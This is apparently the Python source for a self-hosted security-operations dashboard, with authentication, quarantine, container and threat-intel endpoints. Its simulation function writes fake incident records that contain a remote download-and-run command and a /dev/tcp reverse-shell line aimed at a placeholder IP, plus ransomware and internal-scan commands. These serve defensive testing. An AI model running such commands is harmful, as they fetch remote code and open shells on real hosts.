#!/usr/bin/env python3
"""
Guardian SOC Web Dashboard & Unified Real-Time Server (mances-pc).
- Pure Python 3 stdlib (ThreadingHTTPServer + SQLite + PBKDF2-HMAC-SHA256 Auth)
- Supports LAN, Tailscale, and hardened Cloudflare Tunnel / HTTPS Reverse Proxy
  (validated CF-Connecting-IP real-IP rate-limiting & audit logging, Secure cookies, HSTS, noindex)
- Interactive Attack Storyline Viewer, Incident History, Quarantine/Container Manager,
  Local Threat Intel Lookup, and Account Credential Management.
- Runs alongside GuardianRealtimeDaemon (kernel inotify + anti-ransomware canary + lateral movement)
  in a single lightweight process (~25 MB RAM, 0 Docker containers).
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import html
import ipaddress
import json
import os
import re
import secrets
import shutil
import signal
import sys
import time
import urllib.parse
from collections import defaultdict
from http import cookies
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

BASE_DIR = Path(__file__).resolve().parent
sys.path.insert(0, str(BASE_DIR))

import monitor  # noqa: E402
import security_watcher as sw  # noqa: E402
import soc_daemon  # noqa: E402
import soc_engine  # noqa: E402

DEFAULT_ENV_PATH = BASE_DIR / ".env"
UI_HTML_PATH = BASE_DIR / "soc_ui.html"
FAVICON_SVG = (
    '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 64 64">'
    '<rect width="64" height="64" rx="14" fill="#ffffff" stroke="#cbd5e1" stroke-width="2"/>'
    '<path d="M32 9L13 17v14c0 13 8.2 22.8 19 26 10.8-3.2 19-13 19-26V17L32 9z" '
    'fill="#2563eb"/>'
    '<path d="M23.5 32.5l5.8 5.8 11.7-12.5" fill="none" stroke="#ffffff" stroke-width="4.2" '
    'stroke-linecap="round" stroke-linejoin="round"/></svg>'
)

# ==============================================================================
# Password Hashing, Signed Cookies & Login Rate Limiter
# ==============================================================================


def hash_password(password: str, salt_hex: str | None = None) -> str:
    salt = bytes.fromhex(salt_hex) if salt_hex else secrets.token_bytes(16)
    dk = hashlib.pbkdf2_hmac("sha256", password.encode("utf-8"), salt, 200_000)
    return f"pbkdf2_sha256$200000${salt.hex()}${dk.hex()}"


def verify_password(password: str, stored: str) -> bool:
    try:
        alg, iters_s, salt_hex, hash_hex = stored.split("$", 3)
        if alg != "pbkdf2_sha256":
            return False
        dk = hashlib.pbkdf2_hmac("sha256", password.encode("utf-8"), bytes.fromhex(salt_hex), int(iters_s))
        return hmac.compare_digest(dk.hex(), hash_hex)
    except Exception:
        return False


def make_session_token(username: str, secret: str, ttl_seconds: int = 86400) -> tuple[str, str]:
    exp = int(time.time()) + ttl_seconds
    csrf = secrets.token_hex(16)
    payload = f"{username}|{exp}|{csrf}".encode("utf-8")
    b64 = base64.urlsafe_b64encode(payload).decode("ascii")
    sig = hmac.new(secret.encode("utf-8"), b64.encode("ascii"), hashlib.sha256).hexdigest()
    return f"{b64}.{sig}", csrf


def verify_session_token(token: str, secret: str) -> dict[str, str] | None:
    if not token or "." not in token:
        return None
    try:
        b64, sig = token.split(".", 1)
        expected = hmac.new(secret.encode("utf-8"), b64.encode("ascii"), hashlib.sha256).hexdigest()
        if not hmac.compare_digest(sig, expected):
            return None
        raw = base64.urlsafe_b64decode(b64.encode("ascii")).decode("utf-8")
        username, exp_s, csrf = raw.split("|", 2)
        if int(exp_s) < int(time.time()):
            return None
        return {"user": username, "csrf": csrf, "exp": exp_s}
    except Exception:
        return None


USERNAME_RE = re.compile(r"^[A-Za-z0-9._-]{3,32}$")


def validate_username(username: str) -> str:
    u = username.strip()
    if not USERNAME_RE.match(u):
        raise ValueError("Username harus 3–32 karakter (hanya huruf, angka, titik, underscore, atau tanda hubung).")
    return u


def _write_env_updates(env_path: Path, updates: dict[str, str]) -> None:
    existing_lines: list[str] = []
    if env_path.is_file():
        existing_lines = env_path.read_text(encoding="utf-8", errors="replace").splitlines()
    out_lines: list[str] = []
    written: set[str] = set()
    for line in existing_lines:
        s = line.strip()
        if s and not s.startswith("#") and "=" in s:
            k = s.split("=", 1)[0].strip()
            if k in updates:
                out_lines.append(f'{k}="{updates[k]}"')
                written.add(k)
                continue
        out_lines.append(line)
    for k, v in updates.items():
        if k not in written:
            out_lines.append(f'{k}="{v}"')
    env_path.write_text("\n".join(out_lines) + "\n", encoding="utf-8")
    try:
        os.chmod(env_path, 0o600)
    except OSError:
        pass


def ensure_auth_in_env(
    env_path: Path,
    reset_password: str | None = None,
    set_username: str | None = None,
) -> tuple[str, str | None]:
    """Ensure SOC_WEB_USER, SOC_WEB_PASS_HASH, SOC_SESSION_SECRET exist in .env (chmod 600)."""
    kv: dict[str, str] = {}
    if env_path.is_file():
        for line in env_path.read_text(encoding="utf-8", errors="replace").splitlines():
            s = line.strip()
            if s and not s.startswith("#") and "=" in s:
                k, v = s.split("=", 1)
                kv[k.strip()] = v.strip().strip('"').strip("'")

    user = kv.get("SOC_WEB_USER") or "salman"
    generated_plain: str | None = None
    updates: dict[str, str] = {}

    if set_username is not None:
        user = validate_username(set_username)
        updates["SOC_WEB_USER"] = user
    elif "SOC_WEB_USER" not in kv:
        updates["SOC_WEB_USER"] = user

    if reset_password is not None:
        if len(reset_password) < 8:
            raise ValueError("Password minimal 8 karakter.")
        updates["SOC_WEB_PASS_HASH"] = hash_password(reset_password)
        generated_plain = reset_password
    elif "SOC_WEB_PASS_HASH" not in kv:
        generated_plain = f"Soc-{secrets.token_urlsafe(9)}"
        updates["SOC_WEB_PASS_HASH"] = hash_password(generated_plain)

    if "SOC_SESSION_SECRET" not in kv:
        updates["SOC_SESSION_SECRET"] = secrets.token_hex(32)
    if "SOC_WEB_PORT" not in kv:
        updates["SOC_WEB_PORT"] = "8099"

    if updates:
        _write_env_updates(env_path, updates)
    return user, generated_plain


# ==============================================================================
# Quarantine & Docker Containment Helpers
# ==============================================================================


def list_quarantined_files(qdir: Path) -> list[dict[str, Any]]:
    manifest = qdir / "manifest.jsonl"
    items: list[dict[str, Any]] = []
    if not manifest.is_file():
        return items
    for raw in reversed(manifest.read_text(encoding="utf-8", errors="replace").splitlines()):
        raw = raw.strip()
        if not raw:
            continue
        try:
            rec = json.loads(raw)
        except Exception:
            continue
        qp = Path(str(rec.get("quarantined", "")))
        rec["exists"] = qp.is_file()
        rec["id"] = qp.name
        items.append(rec)
    return items[:100]


def list_docker_containers_status() -> list[dict[str, str]]:
    out = soc_engine.run_cmd_safe(
        ["docker", "ps", "-a", "--format", "{{.Names}}\t{{.Image}}\t{{.Status}}\t{{.State}}"],
        timeout=6,
    )
    items: list[dict[str, str]] = []
    for line in out.splitlines():
        parts = line.split("\t")
        if len(parts) >= 4:
            items.append({"name": parts[0], "image": parts[1], "status": parts[2], "state": parts[3]})
    items.sort(key=lambda x: (0 if x["state"] == "paused" else (1 if x["state"] != "running" else 2), x["name"]))
    return items


def _sync_allow_rule_to_baseline(cfg: dict[str, Any], rule_type: str, value: str) -> None:
    """Keep security-state.json baseline in sync when an analyst allowlists a port or container."""
    if rule_type not in ("port", "container"):
        return
    try:
        state_path = Path(cfg.get("sec_state_path") or sw.STATE_PATH)
        state = sw.load_sec_state(state_path)
        changed = False
        if rule_type == "port" and value.isdigit():
            p_i = int(value)
            ports = set(state.get("known_listen_ports", []))
            if p_i not in ports:
                ports.add(p_i)
                state["known_listen_ports"] = sorted(ports)
                changed = True
        elif rule_type == "container":
            kc = dict(state.get("known_containers", {}))
            if value not in kc:
                cdet = sw.get_container_details(value)
                img = str(cdet.get("image") or "allowlisted")
                kc[value] = img
                state["known_containers"] = kc
                meta = dict(state.get("container_meta", {}))
                meta[value] = {"image": img, "first_seen": time.time()}
                state["container_meta"] = meta
                changed = True
        if changed:
            sw.save_sec_state(state_path, state)
    except Exception:
        pass


def trigger_simulation_case(
    store: soc_engine.SocStore,
    cfg: dict[str, Any],
    scenario: str,
    send_telegram: bool = False,
) -> dict[str, Any]:
    """Create a rich, clearly-marked [SIMULASI] Storyline Case for end-to-end verification."""
    if scenario == "ransomware":
        vol = {
            "exe": "/tmp/.crypt_worker (deleted)",
            "exe_deleted_or_memfd": True,
            "exe_sha256": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "ram_binary_saved": "/DATA/AppData/server-guardian-monitor/incidents/SIM/ram_binary.quarantined",
            "cwd": "/DATA/AppData/.guardian_canary",
            "open_fds": ["fd/3 -> /DATA/AppData/.guardian_canary/.00_aaa_guardian_canary.docx", "fd/4 -> socket:[991822]"],
            "suspicious_maps": ["7f8a1000-7f8a9000 r-xp 00000000 00:01 1234 /memfd:crypt_payload (deleted)"],
            "sockets": ["ESTAB 10.0.18.2:49200 -> 198.51.100.44:443"],
            "env_keys": ["PATH", "HOME", "APP_ENV"],
            "process_tree": {
                "ancestry": [
                    {"pid": "1", "user": "root", "comm": "systemd", "cmdline": "/sbin/init"},
                    {"pid": "88120", "user": "www-data", "comm": "php-fpm", "cmdline": "php-fpm: pool www"},
                    {"pid": "99401", "user": "www-data", "comm": "sh", "cmdline": "sh -c /tmp/.crypt_worker --encrypt /DATA/AppData"},
                    {"pid": "99412", "user": "www-data", "comm": ".crypt_worker", "cmdline": "/tmp/.crypt_worker --encrypt /DATA/AppData"},
                ],
                "children": [],
            },
        }
        rec = soc_engine.record_incident(
            store,
            severity="CRITICAL",
            category="RANSOMWARE CANARY / MASS-ENCRYPT",
            title="[SIMULASI] Jebakan Anti-Ransomware Terpicu (< 50ms)",
            mitigation_status="SIGSTOP→DFIR→AUTO-KILLED + CONTAINER PAUSED (php_8_3) ✅",
            source_ip="198.51.100.44",
            dest_ip="198.51.100.44",
            container_name="php_8_3",
            container_ip="10.0.18.2",
            pid="99412",
            user_name="www-data",
            cmdline="/tmp/.crypt_worker --encrypt /DATA/AppData",
            reason="File jebakan .00_aaa_guardian_canary.docx dimodifikasi. Emergency Brake langsung membekukan proses di RAM (SIGSTOP), menyelamatkan deleted binary, lalu membunuh proses & mem-pause container php_8_3 saja (Host aman 100%).",
            volatile_artifacts=vol,
            correlated_logs={
                "web:nginx": ['198.51.100.44 - - [20/Dec/2026:19:30:01 +0800] "POST /upload.php HTTP/1.1" 200 128 "-" "python-requests/2.31"'],
                "auditd": ['type=EXECVE msg=audit(1797766202): a0="/tmp/.crypt_worker" a1="--encrypt" a2="/DATA/AppData"'],
            },
            is_simulated=True,
            allow_geo_network=False,
        )
    elif scenario == "lateral":
        vol = {
            "exe": "/usr/bin/python3",
            "exe_deleted_or_memfd": False,
            "exe_sha256": "a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90",
            "cwd": "/tmp",
            "open_fds": ["fd/3 -> socket:[88412]", "fd/4 -> socket:[88413]"],
            "suspicious_maps": [],
            "sockets": [
                "SYN-SENT 10.0.18.2:41001 -> 192.168.100.1:8728",
                "SYN-SENT 10.0.18.2:41002 -> 172.19.0.3:5432",
                "SYN-SENT 10.0.18.2:41003 -> 172.18.0.2:3306",
                "SYN-SENT 10.0.18.2:41004 -> 10.0.0.5:6379",
            ],
            "env_keys": ["PATH", "PWD"],
            "process_tree": {
                "ancestry": [
                    {"pid": "1", "user": "root", "comm": "systemd", "cmdline": "/sbin/init"},
                    {"pid": "71001", "user": "node", "comm": "node", "cmdline": "node server.js"},
                    {"pid": "71222", "user": "node", "comm": "python3", "cmdline": "python3 /tmp/scan_internal.py 192.168.100.0/24"},
                ],
                "children": [],
            },
        }
        rec = soc_engine.record_incident(
            store,
            severity="CRITICAL",
            category="LATERAL MOVEMENT / INTERNAL SCAN",
            title="[SIMULASI] Lateral Movement & Port Scan Internal (Mikrotik/DB)",
            mitigation_status="SIGSTOP→DFIR→AUTO-KILLED + CONTAINER PAUSED ✅",
            source_ip="10.0.18.2",
            dest_ip="192.168.100.1",
            container_name="demo-webapp",
            container_ip="10.0.18.2",
            pid="71222",
            user_name="node",
            cmdline="python3 /tmp/scan_internal.py 192.168.100.0/24",
            reason="Terdeteksi scanning 4 host internal & port sensitif [3306, 5432, 6379, 8728]. Hanya container pelaku yang dibekukan; jaringan Host/Tailscale/SSH tetap aktif.",
            volatile_artifacts=vol,
            is_simulated=True,
            allow_geo_network=False,
        )
    else:
        # Default: Full Storyline RCE + C2
        vol = {
            "exe": "/usr/bin/bash",
            "exe_deleted_or_memfd": False,
            "exe_sha256": "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            "cwd": "/var/www/html",
            "open_fds": ["fd/0 -> socket:[55210]", "fd/1 -> socket:[55210]", "fd/3 -> /var/www/html/index.php"],
            "suspicious_maps": ["7f120000-7f124000 r-xp /tmp/stage2.so (deleted)"],
            "sockets": ["ESTAB 10.0.18.2:51822 -> 203.0.113.77:4444"],
            "env_keys": ["PATH", "HOME", "USER"],
            "process_tree": {
                "ancestry": [
                    {"pid": "1", "user": "root", "comm": "systemd", "cmdline": "/sbin/init"},
                    {"pid": "88120", "user": "www-data", "comm": "php-fpm", "cmdline": "php-fpm: pool www"},
                    {"pid": "99401", "user": "www-data", "comm": "sh", "cmdline": "sh -c curl -fsSL http://203.0.113.77/p.sh | bash"},
                    {"pid": "99412", "user": "www-data", "comm": "bash", "cmdline": "bash -i >& /dev/tcp/203.0.113.77/4444 0>&1"},
                ],
                "children": [],
            },
        }
        rec = soc_engine.record_incident(
            store,
            severity="CRITICAL",
            category="REVERSE SHELL / RCE",
            title="[SIMULASI] RCE Reverse Shell -> C2 (Storyline Lengkap)",
            mitigation_status="SIGSTOP→DFIR→AUTO-KILLED (SIGKILL) ✅",
            source_ip="203.0.113.77",
            dest_ip="203.0.113.77",
            container_name="php_8_3",
            container_ip="10.0.18.2",
            pid="99412",
            user_name="www-data",
            cmdline="bash -i >& /dev/tcp/203.0.113.77/4444 0>&1",
            reason="Reverse shell dari proses web php-fpm menuju C2 port 4444. Proses dibekukan di RAM (SIGSTOP), bukti forensik diambil, lalu dimatikan otomatis.",
            volatile_artifacts=vol,
            correlated_logs={
                "web:nginx": ['203.0.113.77 - - [20/Dec/2026:19:29:55 +0800] "POST /api/action?cmd=curl+http://203.0.113.77/p.sh HTTP/1.1" 200 64'],
            },
            is_simulated=True,
            allow_geo_network=False,
        )

    if send_telegram:
        header = sw.soc_header("🛡️", "SIMULASI · STORYLINE DFIR", rec["title"], cfg["hostname"], simulated=True)
        body = [
            f"<pre>Kategori : {html.escape(rec['category'][:26])}\n"
            f"MITRE    : {html.escape(rec['mitre_id'])}\n"
            f"Container: {html.escape(rec['container_name'] or 'Host OS')} ({html.escape(rec['container_ip'] or '-')})\n"
            f"Mitigasi : {html.escape(rec['mitigation_status'][:28])}</pre>",
            "",
            f"🔍 <b>Ringkasan:</b> {html.escape(rec['storyline'].get('reason', '-'))}",
            "",
            sw.DIVIDER,
            soc_engine.format_storyline_telegram_footer(rec),
        ]
        monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], "\n".join(header + body), dry_run=False)
    return rec


# ==============================================================================
# Clean Operational SOC Web UI Loader (soc_ui.html)
# ==============================================================================


def load_ui_html() -> bytes:
    if UI_HTML_PATH.is_file():
        return UI_HTML_PATH.read_bytes()
    return b"<!doctype html><html><body><h1>soc_ui.html not found</h1></body></html>"


# ==============================================================================
# HTTP Server Implementation
# ==============================================================================


class GuardianSocServer(ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True

    def __init__(
        self,
        addr: tuple[str, int],
        store: soc_engine.SocStore,
        cfg: dict[str, Any],
        daemon: soc_daemon.GuardianRealtimeDaemon | None,
        auth_user: str,
        auth_hash: str,
        session_secret: str,
        env_path: Path = DEFAULT_ENV_PATH,
    ) -> None:
        super().__init__(addr, GuardianSocHandler)
        self.store = store
        self.cfg = cfg
        self.daemon = daemon
        self.auth_user = auth_user
        self.auth_hash = auth_hash
        self.session_secret = session_secret
        self.env_path = env_path
        self.login_fails: dict[str, list[float]] = defaultdict(list)


class GuardianSocHandler(BaseHTTPRequestHandler):
    server: GuardianSocServer

    def log_message(self, fmt: str, *args: Any) -> None:
        return  # quiet clean logging

    def _is_local_proxy(self) -> bool:
        return self.client_address[0] in ("127.0.0.1", "::1", "::ffff:127.0.0.1")

    def _client_ip(self) -> str:
        """Return real client IP, trusting CF-Connecting-IP/XFF ONLY from local reverse proxy."""
        raw_peer = self.client_address[0]
        if self._is_local_proxy():
            candidates: list[str] = []
            cf_ip = (self.headers.get("CF-Connecting-IP") or "").strip()
            if cf_ip:
                candidates.append(cf_ip)
            xff = (self.headers.get("X-Forwarded-For") or "").strip()
            if xff:
                candidates.append(xff.split(",")[0].strip())
            for cand in candidates:
                try:
                    return str(ipaddress.ip_address(cand))
                except ValueError:
                    continue
        return raw_peer

    def _is_https(self) -> bool:
        if not self._is_local_proxy():
            return False
        proto = (self.headers.get("X-Forwarded-Proto") or "").strip().lower()
        if proto == "https":
            return True
        cf_vis = (self.headers.get("CF-Visitor") or "").lower()
        return '"https"' in cf_vis

    def _cookie_header(self, tok: str, max_age: int) -> str:
        base = f"guardian_soc_sid={tok}; Path=/; HttpOnly; SameSite=Strict; Max-Age={max_age}"
        if self._is_https():
            base += "; Secure"
        return base

    def _sec_headers(self) -> None:
        self.send_header("X-Frame-Options", "DENY")
        self.send_header("X-Content-Type-Options", "nosniff")
        self.send_header("Referrer-Policy", "no-referrer")
        self.send_header("Cache-Control", "no-store")
        self.send_header("X-Robots-Tag", "noindex, nofollow, noarchive")
        if self._is_https():
            self.send_header("Strict-Transport-Security", "max-age=31536000; includeSubDomains")
        self.send_header(
            "Content-Security-Policy",
            "default-src 'self' 'unsafe-inline'; "
            "style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; "
            "font-src 'self' https://fonts.gstatic.com; "
            "img-src 'self' data:",
        )

    def _send_json(self, data: dict[str, Any], status: int = 200, extra_headers: dict[str, str] | None = None) -> None:
        raw = json.dumps(data, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self._sec_headers()
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(raw)))
        if extra_headers:
            for k, v in extra_headers.items():
                self.send_header(k, v)
        self.end_headers()
        self.wfile.write(raw)

    def _send_bytes(self, body: bytes, content_type: str, status: int = 200, extra_headers: dict[str, str] | None = None) -> None:
        self.send_response(status)
        self._sec_headers()
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(body)))
        if extra_headers:
            for k, v in extra_headers.items():
                self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def _read_json_body(self) -> dict[str, Any]:
        length = int(self.headers.get("Content-Length", "0") or "0")
        if length <= 0 or length > 262_144:
            return {}
        raw = self.rfile.read(length)
        try:
            return json.loads(raw.decode("utf-8", errors="replace"))
        except Exception:
            return {}

    def _get_session(self) -> dict[str, str] | None:
        raw_cookie = self.headers.get("Cookie", "")
        if not raw_cookie:
            return None
        c = cookies.SimpleCookie()
        try:
            c.load(raw_cookie)
        except Exception:
            return None
        m = c.get("guardian_soc_sid")
        if not m:
            return None
        return verify_session_token(m.value, self.server.session_secret)

    def _require_auth(self, check_csrf: bool = False) -> dict[str, str] | None:
        sess = self._get_session()
        if not sess:
            self._send_json({"error": "Silakan login terlebih dahulu"}, status=401)
            return None
        if check_csrf:
            tok = self.headers.get("X-CSRF-Token", "")
            if not hmac.compare_digest(tok, sess["csrf"]):
                self._send_json({"error": "CSRF token tidak valid"}, status=403)
                return None
        return sess

    def do_GET(self) -> None:
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        qs = urllib.parse.parse_qs(parsed.query)

        if path == "/" or path == "/index.html":
            self._send_bytes(load_ui_html(), "text/html; charset=utf-8")
            return
        if path == "/favicon.svg":
            self._send_bytes(FAVICON_SVG.encode("utf-8"), "image/svg+xml")
            return
        if path == "/robots.txt":
            self._send_bytes(b"User-agent: *\nDisallow: /\n", "text/plain; charset=utf-8")
            return
        if path == "/health":
            self._send_json({"ok": True, "service": "guardian-soc"})
            return

        sess = self._require_auth()
        if not sess:
            return

        if path == "/api/overview":
            stats = self.server.store.get_stats()
            q_items = [q for q in list_quarantined_files(self.server.cfg["quarantine_dir"]) if q.get("exists")]
            containers = list_docker_containers_status()
            paused_count = sum(1 for c in containers if c["state"] == "paused")
            daemon_st = (
                self.server.daemon.status
                if self.server.daemon
                else {"inotify_active": False, "canary_dirs": [], "auditd_active": False}
            )
            self._send_json(
                {
                    "ok": True,
                    "user": sess["user"],
                    "csrf": sess["csrf"],
                    "stats": stats,
                    "daemon": daemon_st,
                    "quarantine_count": len(q_items),
                    "paused_count": paused_count,
                    "policy_count": int(stats.get("policy_block_count", 0)) + int(stats.get("policy_allow_count", 0)),
                }
            )
            return

        if path == "/api/incidents":
            q = (qs.get("q") or [""])[0]
            sev = (qs.get("severity") or [""])[0]
            cat = (qs.get("category") or [""])[0]
            verd = (qs.get("verdict") or [""])[0]
            sim = (qs.get("sim") or ["1"])[0] != "0"
            items = self.server.store.list_incidents(
                limit=500, severity=sev, category=cat, query=q, include_simulated=sim, verdict=verd
            )
            self._send_json({"ok": True, "incidents": items})
            return

        if path == "/api/policies":
            mode = (qs.get("mode") or [""])[0]
            rtype = (qs.get("type") or [""])[0]
            items = self.server.store.list_policy_rules(mode=mode, rule_type=rtype)
            self._send_json({"ok": True, "policies": items})
            return

        if path.startswith("/api/incidents/") and path.endswith("/markdown"):
            cid = urllib.parse.unquote(path[len("/api/incidents/") : -len("/markdown")])
            inc = self.server.store.get_incident(cid)
            if not inc:
                self._send_json({"error": "Case tidak ditemukan"}, status=404)
                return
            md = soc_engine.render_storyline_markdown(inc).encode("utf-8")
            self._send_bytes(
                md,
                "text/markdown; charset=utf-8",
                extra_headers={"Content-Disposition": f'attachment; filename="{cid}-storyline.md"'},
            )
            return

        if path.startswith("/api/incidents/") and path.endswith("/download-ram-binary"):
            cid = urllib.parse.unquote(path[len("/api/incidents/") : -len("/download-ram-binary")])
            inc = self.server.store.get_incident(cid)
            if not inc:
                self._send_json({"error": "Case tidak ditemukan"}, status=404)
                return
            vol = (inc.get("storyline") or {}).get("volatile_ram") or {}
            saved = str(vol.get("ram_binary_saved") or "")
            if not saved:
                self._send_json({"error": "Case ini tidak memiliki binary RAM tersimpan"}, status=404)
                return
            sp = Path(saved).resolve()
            if not str(sp).startswith(str(soc_engine.INCIDENTS_DIR.resolve())) or not sp.is_file():
                self._send_json({"error": "File binary RAM tidak tersedia di disk"}, status=404)
                return
            try:
                zbytes, zname = soc_engine.build_safe_evidence_zip(
                    sp,
                    f"{cid}-{sp.name}",
                    {"case_id": cid, "original_exe": vol.get("exe", "-"), "category": inc.get("category", "-")},
                )
                self.server.store.log_audit(sess["user"], "DOWNLOAD_RAM_BINARY_ZIP", cid, zname)
                self._send_bytes(
                    zbytes,
                    "application/zip",
                    extra_headers={"Content-Disposition": f'attachment; filename="{zname}"'},
                )
            except Exception as exc:
                self._send_json({"error": str(exc)}, status=500)
            return

        if path.startswith("/api/incidents/"):
            cid = urllib.parse.unquote(path[len("/api/incidents/") :])
            inc = self.server.store.get_incident(cid)
            if not inc:
                self._send_json({"error": "Case tidak ditemukan"}, status=404)
                return
            sl = inc.setdefault("storyline", {})
            if not sl.get("payload_analysis") and inc.get("cmdline"):
                sl["payload_analysis"] = soc_engine.analyze_payload_forensics(
                    inc["cmdline"], store=self.server.store, allow_geo_network=False
                )
            suggested = self.server.store.suggest_case_indicators(inc)
            self._send_json({"ok": True, "incident": inc, "suggested_indicators": suggested})
            return

        if path == "/api/containment":
            self._send_json(
                {
                    "ok": True,
                    "containers": list_docker_containers_status(),
                    "quarantined": list_quarantined_files(self.server.cfg["quarantine_dir"]),
                }
            )
            return

        if path.startswith("/api/containers/") and path.endswith("/logs"):
            cname = urllib.parse.unquote(path[len("/api/containers/") : -len("/logs")])
            if not re.match(r"^[a-zA-Z0-9_.-]{1,64}$", cname):
                self._send_json({"error": "Nama container tidak valid"}, status=400)
                return
            import subprocess
            try:
                res = subprocess.run(
                    ["docker", "logs", "--tail", "120", "--timestamps", cname],
                    capture_output=True,
                    text=True,
                    timeout=6,
                    check=False,
                )
                combined = ((res.stdout or "") + "\n" + (res.stderr or "")).strip()
            except Exception:
                combined = ""
            details = sw.get_container_details(cname)
            self._send_json(
                {
                    "ok": True,
                    "name": cname,
                    "logs": soc_engine.redact_secrets(combined)[-24000:],
                    "details": details,
                }
            )
            return

        if path.startswith("/api/quarantine/") and path.endswith("/preview"):
            qid = urllib.parse.unquote(path[len("/api/quarantine/") : -len("/preview")])
            if "/" in qid or "\\" in qid or ".." in qid:
                self._send_json({"error": "ID tidak valid"}, status=400)
                return
            qp = (self.server.cfg["quarantine_dir"] / qid).resolve()
            if not str(qp).startswith(str(self.server.cfg["quarantine_dir"].resolve())) or not qp.is_file():
                self._send_json({"error": "File tidak ditemukan"}, status=404)
                return
            try:
                os.chmod(qp, 0o400)
                raw = qp.read_bytes()[:4096]
                os.chmod(qp, 0o000)
                preview = raw.decode("utf-8", errors="replace")
            except OSError as exc:
                preview = f"(Gagal membaca: {exc})"
            self._send_json({"ok": True, "preview": preview})
            return

        if path.startswith("/api/quarantine/") and path.endswith("/download"):
            qid = urllib.parse.unquote(path[len("/api/quarantine/") : -len("/download")])
            if "/" in qid or "\\" in qid or ".." in qid:
                self._send_json({"error": "ID tidak valid"}, status=400)
                return
            qp = (self.server.cfg["quarantine_dir"] / qid).resolve()
            if not str(qp).startswith(str(self.server.cfg["quarantine_dir"].resolve())) or not qp.is_file():
                self._send_json({"error": "File tidak ditemukan"}, status=404)
                return
            meta_row = next((x for x in list_quarantined_files(self.server.cfg["quarantine_dir"]) if x.get("id") == qid), {})
            try:
                zbytes, zname = soc_engine.build_safe_evidence_zip(
                    qp,
                    meta_row.get("original") or qid,
                    {
                        "quarantine_id": qid,
                        "original_path": meta_row.get("original", "-"),
                        "reason": meta_row.get("reason", "-"),
                        "quarantined_at": meta_row.get("ts", "-"),
                    },
                )
                self.server.store.log_audit(sess["user"], "DOWNLOAD_QUARANTINE_ZIP", qid, zname)
                self._send_bytes(
                    zbytes,
                    "application/zip",
                    extra_headers={"Content-Disposition": f'attachment; filename="{zname}"'},
                )
            except Exception as exc:
                self._send_json({"error": str(exc)}, status=500)
            return

        if path == "/api/intel/lookup":
            q = (qs.get("q") or [""])[0].strip()
            if not q or len(q) > 200:
                self._send_json({"error": "Input tidak valid"}, status=400)
                return
            ioc = self.server.store.lookup_ioc(q)
            target_host = q
            if "://" in target_host:
                target_host = (urllib.parse.urlparse(target_host).hostname or target_host)
            resolved_ip = ""
            geo: dict[str, Any] = {}
            try:
                import ipaddress as _ip
                _ip.ip_address(target_host.strip("[]"))
                geo = self.server.store.get_geoip(target_host, allow_network=True)
            except ValueError:
                if "." in target_host and len(target_host) < 190:
                    import socket as _sock
                    old_t = _sock.getdefaulttimeout()
                    try:
                        _sock.setdefaulttimeout(1.5)
                        resolved_ip = _sock.gethostbyname(target_host)
                        geo = self.server.store.get_geoip(resolved_ip, allow_network=True)
                        if not ioc.get("matched"):
                            ip_ioc = self.server.store.lookup_ioc(resolved_ip)
                            if ip_ioc.get("matched"):
                                ioc = ip_ioc
                    except Exception:
                        pass
                    finally:
                        _sock.setdefaulttimeout(old_t)
            self._send_json({"ok": True, "query": q, "resolved_ip": resolved_ip, "threat_intel": ioc, "geoip": geo})
            return

        if path == "/api/audit":
            self._send_json({"ok": True, "events": self.server.store.list_audit_events(50)})
            return

        self._send_json({"error": "Endpoint tidak ditemukan"}, status=404)

    def do_POST(self) -> None:
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path

        if path == "/api/login":
            client_ip = self._client_ip()
            now = time.time()
            fails = [t for t in self.server.login_fails[client_ip] if now - t < 300]
            self.server.login_fails[client_ip] = fails
            if len(fails) >= 6:
                self._send_json({"error": "Terlalu banyak percobaan gagal. Coba lagi 5 menit."}, status=429)
                return
            body = self._read_json_body()
            u = str(body.get("username", "")).strip()
            p = str(body.get("password", ""))
            if hmac.compare_digest(u, self.server.auth_user) and verify_password(p, self.server.auth_hash):
                self.server.login_fails[client_ip] = []
                tok, csrf = make_session_token(u, self.server.session_secret)
                self.server.store.log_audit(u, "LOGIN", client_ip, "Berhasil masuk Web Guardian SOC")
                self._send_json(
                    {"ok": True, "user": u, "csrf": csrf},
                    extra_headers={"Set-Cookie": self._cookie_header(tok, 86400)},
                )
            else:
                self.server.login_fails[client_ip].append(now)
                self.server.store.log_audit(u or "unknown", "LOGIN_FAIL", client_ip, "Password/username salah")
                self._send_json({"error": "Username atau password salah"}, status=401)
            return

        if path == "/api/logout":
            self._send_json(
                {"ok": True},
                extra_headers={"Set-Cookie": self._cookie_header("", 0)},
            )
            return

        sess = self._require_auth(check_csrf=True)
        if not sess:
            return

        if path == "/api/account/update":
            client_ip = self._client_ip()
            now = time.time()
            fails = [t for t in self.server.login_fails[client_ip] if now - t < 300]
            self.server.login_fails[client_ip] = fails
            if len(fails) >= 6:
                self._send_json({"error": "Terlalu banyak percobaan gagal. Coba lagi 5 menit."}, status=429)
                return
            body = self._read_json_body()
            current_pw = str(body.get("current_password", ""))
            new_user_raw = str(body.get("new_username", "")).strip()
            new_pw = str(body.get("new_password", ""))
            if not verify_password(current_pw, self.server.auth_hash):
                self.server.login_fails[client_ip].append(now)
                self.server.store.log_audit(sess["user"], "CHANGE_ACCOUNT_FAIL", client_ip, "Password saat ini salah")
                self._send_json({"error": "Password saat ini salah"}, status=403)
                return
            try:
                target_user = validate_username(new_user_raw) if new_user_raw else self.server.auth_user
            except ValueError as exc:
                self._send_json({"error": str(exc)}, status=400)
                return
            if new_pw and len(new_pw) < 10:
                self._send_json({"error": "Password baru minimal 10 karakter."}, status=400)
                return
            updates: dict[str, str] = {}
